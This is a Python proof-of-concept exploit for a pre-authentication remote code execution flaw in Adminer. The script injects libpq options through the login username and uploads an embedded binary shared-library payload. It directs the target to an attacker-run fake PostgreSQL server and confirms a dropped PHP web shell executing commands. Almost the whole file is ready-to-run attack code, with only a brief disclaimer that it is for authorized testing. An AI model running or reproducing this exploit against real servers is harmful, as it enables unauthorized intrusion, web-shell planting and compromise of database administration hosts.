#!/usr/bin/env python3
"""
Adminer GHSA-ppcf-545x-q33p — Pre-Auth RCE Proof of Concept
===========================================================

Exploits the NUL byte in the PDO PostgreSQL database name (db=a%00) to make
libpq interpret the Adminer username as connection options. An attacker
hostname and sslkey=/proc/self/fd/<fd>:k cause OpenSSL to load the uploaded
shared library as an engine, executing its constructor.

Usage:
    python3 poc.py https://target.example/adminer.php --server gitee.com:2222
    python3 poc.py https://target.example/adminer.php \
        --advertise ATTACKER_IP:5432 --listen 0.0.0.0:5432

For authorized security testing and education only.
"""
import argparse
import base64
import html
import os
import re
import socketserver
import sys
import threading
import time
import zlib
from urllib.parse import urlencode, urlparse, urlunparse

import requests

try:
    import urllib3

    urllib3.disable_warnings()
except Exception:
    pass

UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/126.0 Safari/537.36"
)

# File descriptor candidates, ordered by how commonly they are observed.
FD_CANDIDATES = [6, 5, 11, 15, 7, 8, 9, 10, 12, 13, 14, 16, 4, 3]

SHELL_NAME = "adminer_poc.php"
MARKER = "ADMINER_POC_OK"

# zlib-compressed base64 of the payload shared library (Linux x86_64).
# Source: see README.md -> Payload.
LIB_B64 = "eNrtmFtsHFcZx8/seO11HNvrdSaxk0K3UdwkD14njp24ca7OzW7uTtMmrctkvDvrnWZ3Z7qzGzstlIiokABB7QMlgFSFB1CLhBQhhEJRW7dUARVURTyggCoRgSLcB0pRoaKqFPOdmXO8uxNvIqSqL/x/1sx3me879zmzx1/etW93SFGYRGVbWNlibJuUi5QK3wCL0H0Z62T1ZNdVxgXktFItI8KviLxa3BNWqiSLlvPCdMWFP65Vy2lZryyoIo+39YbIu9FVLa+IauILqvNCIm9G5M10VUtH5DmB/o3eLKbq/of65OgeEnnTdaI/AblIxEkpx/Aw5dWzTw9eW2wef0MNf0sNv1bDf08N/3K62lgj9beyJf5MyD/F8yqstzxNrLTUauQxm1j1fHO5lM0VUcd9T/96wQ8bRF+YiJNjqXjvgL/GasHXBEvbjpln6cmCVTRZOpm1XZO5p92imWNu1jQdZqRyVt4s6I6d1B0jxbLWeDLh2on1bM++kaEdem+iN9E/tx7kupHr2FmpzI135fs4VeEPVfjPVPjVCv+5Cn/l+/Zchb+yr5OV7U44GYdZqfiWeGVnrFSiOFWM927pSZmnevKlbHYw7kwGo8gTDGObtlKBcTOZsePLt+/cP3Jg16h+6OAO/eDesfzywbiVjq+yXNcsrlqh79n10GMrkysfX706/nTcMVy3mCmUKv2D8S/Ft1bvVQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA/n9RlqmDi7ik60SUsTXCv0g+f2qUKVNRZdnChshzFLSCfPfQtYpiv8ADtrdEvxra0Vw/dFYNHaGgQPlHh8/fPHJo+MLmm+/fmh2+0P8uiZlH6MHws9PFFeRf9Y9bs6+NkuMV3oTh828Mn//VzG5P/fPMAS4vbP4FT+Ixr3sxZ9+KPPb4e6Ne+bP9f2qje9e7dG+9dxtp3M7wR+/dmCW6fs9tnvfeNc9+m9shbk979pvcVrl92bNf4XYdty+ROTdOQvYK+XkhZX8/mZ21K+MahDyjVsd1CNkYsD8O5C8R8qLIDwl7SkjhZsdWKlXzJeutlw0XiU2B+sJCDoiCFgh7WMh/3/Lbc13k1wn/f4TdKewbXX79ywLj8YHoz0si/pawrwh7NtDfIDNd8z95QfP9PxLy50JeFfIPQsr29c/N3yGpDs25jtz2NrQpXS3tYbUlumRZS5sSo1EM9bGR9o1Ng00hGjpVUUbaaTDuI98GGtLwCqa2bGlqIrWeq01NW0ht6CN1pH1rp0yLePFUWOP9jOcvSCi88G0d3xnqVFt41Epqb1MfCy3xTR608PxXFLa2vY3600yq4qstXydvqOP5ISq21Xd/e6iTP4kmFC85vLJzpH1T51YqsS3sVRdr9UT7YhJ++bRe2hXeXN/Qmr0Gc2OAzMVls7npJK2UJe3k2EQFdixmsoDOVhqvpRu8kpeJqpvKVbOrqlw0EeWbNOmfY1Ex9Yfpiotp4ltIaJCPfLRRjYlFpu7hC46/+1EWfp8vZqXepuRIQygtQqO3hYZY6Cx/GGtUc7c9PMJCl/jDxY3q8tse7qWXhkp/gwfEG9VpGXCNt/2AfPsbefyCynYrD/+W31u9V6uk8IaN0n3hIN0eEHHNF2gYxoXRohwNuRTwIvnywtd6mYxnygHKWm8mqT+tCi+t7awqbiz2CNnt43T7GjU33LDoLInr6jrtZXr4d9LVfqa9Rvq/uD4Q0T5UhP5AVLsi9Y0d2stSH4xrl2X8plXaTenfvEb7ltS3DGi/k/rWbdr3pT40rD0j9R2HtOtS33lM40P9Mdd3n9A6yK9S69XhjPaxbOeDzuIfh4S+t+OSqh2nqAiP2j+p7eK7GdcPTGkK+e/n+uEz2nryd3N99CvaQRl/5KzGh7uP60fPaSMUs43rjz+n8SHby3X9opaimo5y/cQlbSETLTJe0p6gXJ3r45e1ZtJPcD15RbuqiNalprUfyJam39LuJb/JYzK/0X5Kvkmu566xMP8shOtifI3EbtGDJe9yjc9VeZ0prP1eiuertO5i+EF6Fo6El/I9OxT+m7fKYw/Q8w6+xavdXuwLPPa7sUOq+CDEHuWaQRV0xngf2h26fYMHdYe3U4ENkXJ1Ebb0HD2N8WW8bJKvqNd5N9r4qmLRPrrXv6p6Hh7Goh/yllxT3uTrjd9YeDX31DF95KCetFNm8lSR6emCaRZMV89abpGV8q41kTdTcTdjFypMK0+Rp4rGeNbU7XTaNcm0symp79jYc9Q1C25Pie49O+1kKWfmi25PwUyXsqbrFOwnzGTRqzdrJ0/qpPJUT5ao7PV90uVrOaNwkoqjxmWNCdfLmyxYRVN3igXPKphGyjOMVM7KmwXdsZN6smj7T/10JtqezBikZ03TofKsrJm3mZ4sFWgEsqVcnulOwTxFMRapQhTtopH1aiyaeZa2Hbq7p92imWNe+8vjkrXzE0z3Bmu8lBaaPm4kT5YczyFHlxvpZNZ2Ta+FfgQJaZfSZcM1Tplly+/4nOn13LdyNIVz2WY+VU6Whp8rLS+VG5WD5hgpmr4xb/rG+PSNzU3fWPX0jYm07omMa3Q7TjLd3d/XP9X95Lp1TjcV1eMYp7O2kUok/bqtlKmnjKJBE7t9dHT7cf3IyKO79IeOH9ql617E7pF9u1gya+Qn4qeodsvOx3t7E2sTA0wv5akpqXViAfRKR+/84fusPM33xvi+fTul674Q/1h9xPdwRfmkpZkLxd/3lU+nu4FR2+44O6mzY/vspJEde8jMOWN83fDXbOwpa4Jf3VMD6/X1fd2TVj5lT7rdaxJrNyTWjmWtcX4lx6x8Mlui8AmTqrWS3RPc+xlV0zNu0ftaPO2Y7mdZI2PlRUNT4xZTlp3I8I+3WyyUkkVvjZCDdi+vbaTSx7zspAQqy88o5WkHS/k6fd1D8suutijh1gUT4cZIz/HIT8LhZ1+tbzoWamKKcudzlPcb+Z+zQX+T99NkYdUPHs5+77d5622/c/nZKjZP+ctr+FfX8K+p4d9Qw7+ZrjY6lchfP3O/zBOp03n3dI4lJvKlhHiTqgy94JsZw80wcec5tN0mCmbW4IbQnGyRNNt7zRNmhrY7I2fqmVShbLFE0ZyiKC/UyltF3SgUjNNekUbOSlJddlEUZGYLNt+RUhZtq4mUOV6a4BuuVI3xcdqrpWXl07bUvbYl7Rx/kecS6e1lCeopfbZIZijG13xZsfJu+4j4W37a2z7lti0+AP6HJLiD6juPH9i+f2THp3F+n1tj1ec9KV+qOA8qNc6h/Cwm0+R5TcqWwPk3UDxbLM520pbnOynjgfrrAu3vouujinx53rweyFcC50tJjzjLhgLnUym3BfLrArJfnKVDgfOwlMPzjHfwvamryJfnfSk7arRf+veI/KHAeV/KqYr86Dz5h8Uz+X8JeTCS8nKgxdFA+4+LfNn+6TqlSi4KxAfnbyKQf13kSbkzEB+cvydFvvx/hdwn4+Hq/bJW+ycD+WdE/hmRf+Iu+V8Ua1wN/D/jhsiP3KX950TdauD/FjMi31Gq/x8TCbTjedH+4P9zjjUoVeu3Vv3fEz6Zf1HkXxT5mcid1+/LNf4HI/PX32X9/6xG/jsif69y5/w3a+R3Nvret9U7578jfGsC/r8u9CN/GZo/X8o/1sh/sdWPWMXunP+XGu2/KvK7Qndu//uVe3cFH7T5kR8Ie6l494Lv/0cVc1/JjZhYv3cZf+6YL3+m3Y98+C7z/1/PL/EG"


def embedded_payload() -> bytes:
    return zlib.decompress(base64.b64decode(LIB_B64))


def opts_for(fd: int) -> str:
    """libpq options injected through the username field."""
    return (
        "sslmode=require "
        "sslcert=/etc/ssl/certs/ca-certificates.crt "
        f"sslkey=/proc/self/fd/{fd}:k "
        "application_name=z"
    )


def base_dir(url: str) -> str:
    p = urlparse(url)
    path = p.path.rsplit("/", 1)[0] + "/"
    return urlunparse((p.scheme, p.netloc, path, "", "", ""))


class FakePGHandler(socketserver.BaseRequestHandler):
    """Minimal TCP endpoint that accepts libpq's SSLRequest with 'S'."""

    def handle(self):
        sock = self.request
        try:
            sock.settimeout(2)
            try:
                sock.recv(8)  # PostgreSQL SSLRequest packet
            except Exception:
                pass
            sock.sendall(b"S")  # SSL supported

            # Keep the connection alive while libpq loads the OpenSSL engine.
            deadline = time.time() + 2
            while time.time() < deadline:
                try:
                    data = sock.recv(8192)
                    if not data:
                        break
                except Exception:
                    break
        finally:
            try:
                sock.close()
            except Exception:
                pass


class ThreadingTCPServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def start_fake_pg(listen: str):
    host, port = listen.rsplit(":", 1)
    server = ThreadingTCPServer((host, int(port)), FakePGHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def exploit(url: str, db_server: str, lib: bytes, timeout: int = 12) -> int:
    session = requests.Session()
    session.headers.update(
        {
            "User-Agent": UA,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
        }
    )

    try:
        resp = session.get(url, timeout=timeout, verify=False, allow_redirects=True)
    except Exception as exc:
        print(f"[-] GET failed: {exc}")
        return 1

    final = resp.url
    text = resp.text or ""
    if "adminer" not in text.lower():
        print(f"[-] Target does not look like Adminer (HTTP {resp.status_code})")
        return 1

    match = re.search(r"name=['\"]token['\"] value=['\"]([^'\"]+)", text)
    if not match:
        print("[-] Could not find Adminer login token")
        return 1
    token = match.group(1)

    print(f"[*] Target: {final}")
    print(f"[*] Fake DB server given to target: {db_server}")
    print(f"[*] Trying file descriptor candidates: {FD_CANDIDATES}")

    for fd in FD_CANDIDATES:
        user = opts_for(fd)

        login_data = [
            ("token", token),
            ("auth[driver]", "pgsql"),
            ("auth[server]", db_server),
            ("auth[username]", user),
            ("auth[password]", "x"),
            ("auth[db]", "a"),
        ]

        try:
            session.post(
                final,
                data=login_data,
                timeout=timeout,
                verify=False,
                allow_redirects=False,
                headers={"Referer": final, "Connection": "close"},
            )
        except Exception as exc:
            print(f"[-] fd {fd}: login POST failed: {exc}")
            continue

        params = [
            ("pgsql", db_server),
            ("username", user),
            ("db", "a\x00"),
            ("ext", "pdo"),
        ]
        query_url = final + ("&" if "?" in final else "?") + urlencode(params)

        started = time.time()
        try:
            r2 = session.post(
                query_url,
                data=lib,
                timeout=timeout,
                verify=False,
                allow_redirects=False,
                headers={
                    "Content-Type": "application/octet-stream",
                    "Referer": final,
                    "Connection": "close",
                },
            )
        except Exception as exc:
            print(f"[-] fd {fd}: trigger POST failed: {exc}")
            continue
        elapsed = time.time() - started
        body = html.unescape(r2.text or "")

        if "could not bind to the requested symbol name" in body:
            print(f"[+] Engine loaded with fd={fd} ({elapsed:.2f}s)")
            shell_url = base_dir(final) + SHELL_NAME + "?c=id"
            try:
                check = session.get(
                    shell_url + "&z=" + str(time.time()),
                    timeout=min(timeout, 10),
                    verify=False,
                )
            except Exception as exc:
                print(f"[!] Shell check failed: {exc}")
                return 1

            if MARKER in (check.text or ""):
                print(f"[+] RCE confirmed via {shell_url}\n")
                print((check.text or "").strip())
                return 0

            print(f"[!] Engine loaded but marker shell not found at {shell_url}")
            print(f"    HTTP {check.status_code}: {(check.text or '')[:200]!r}")
            return 1

        if "could not load SSL engine" in body:
            print(f"[-] fd {fd}: wrong file descriptor")
            continue

        if "SQLSTATE" in body:
            print("[!] PDO connected but could not reach the fake server.")
            print("    Check outbound connectivity or --server/--advertise.")
            return 1
        if "Invalid credentials" in body:
            print("[-] PDO PostgreSQL path unavailable (Invalid credentials).")
            return 1
        if "None of the supported PHP extensions" in body:
            print("[-] pdo_pgsql is not available on the target.")
            return 1
        if "Too many unsuccessful logins" in body:
            print("[-] Too many unsuccessful login attempts (Adminer login limit).")
            return 1
        if "Session expired" in body:
            print("[-] Adminer session expired.")
            return 1

        print(f"[-] fd {fd}: unexpected response HTTP {r2.status_code}")
        print(f"    {(body or '')[:200]!r}")
        return 1

    print("[-] No working file descriptor found.")
    return 1


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Adminer GHSA-ppcf-545x-q33p pre-auth RCE PoC"
    )
    parser.add_argument("url", help="Adminer URL (e.g. https://host/adminer.php)")
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument(
        "--server",
        help="host:port the target connects to (any TCP service sending 'S' first)",
    )
    group.add_argument(
        "--advertise",
        help="host:port to give the target; starts the built-in fake server",
    )
    parser.add_argument(
        "--listen",
        default="0.0.0.0:5432",
        help="listen address for the built-in fake server (default: 0.0.0.0:5432)",
    )
    parser.add_argument(
        "--payload",
        default=None,
        help="optional external payload shared library (default: embedded lib.so)",
    )
    parser.add_argument("--timeout", type=int, default=12, help="HTTP timeout in seconds")
    args = parser.parse_args()

    if args.payload:
        if not os.path.isfile(args.payload):
            print(f"[-] Payload not found: {args.payload}")
            return 1
        with open(args.payload, "rb") as f:
            lib = f.read()
    else:
        lib = embedded_payload()

    # Ensure the body is over PHP's 16 KB temp-file threshold.
    if len(lib) < 17000:
        lib += b"\x00" * (17000 - len(lib))

    if args.advertise:
        print(f"[*] Starting built-in fake PostgreSQL server on {args.listen}")
        start_fake_pg(args.listen)
        db_server = args.advertise
    else:
        db_server = args.server

    return exploit(args.url, db_server, lib, timeout=args.timeout)


if __name__ == "__main__":
    sys.exit(main())
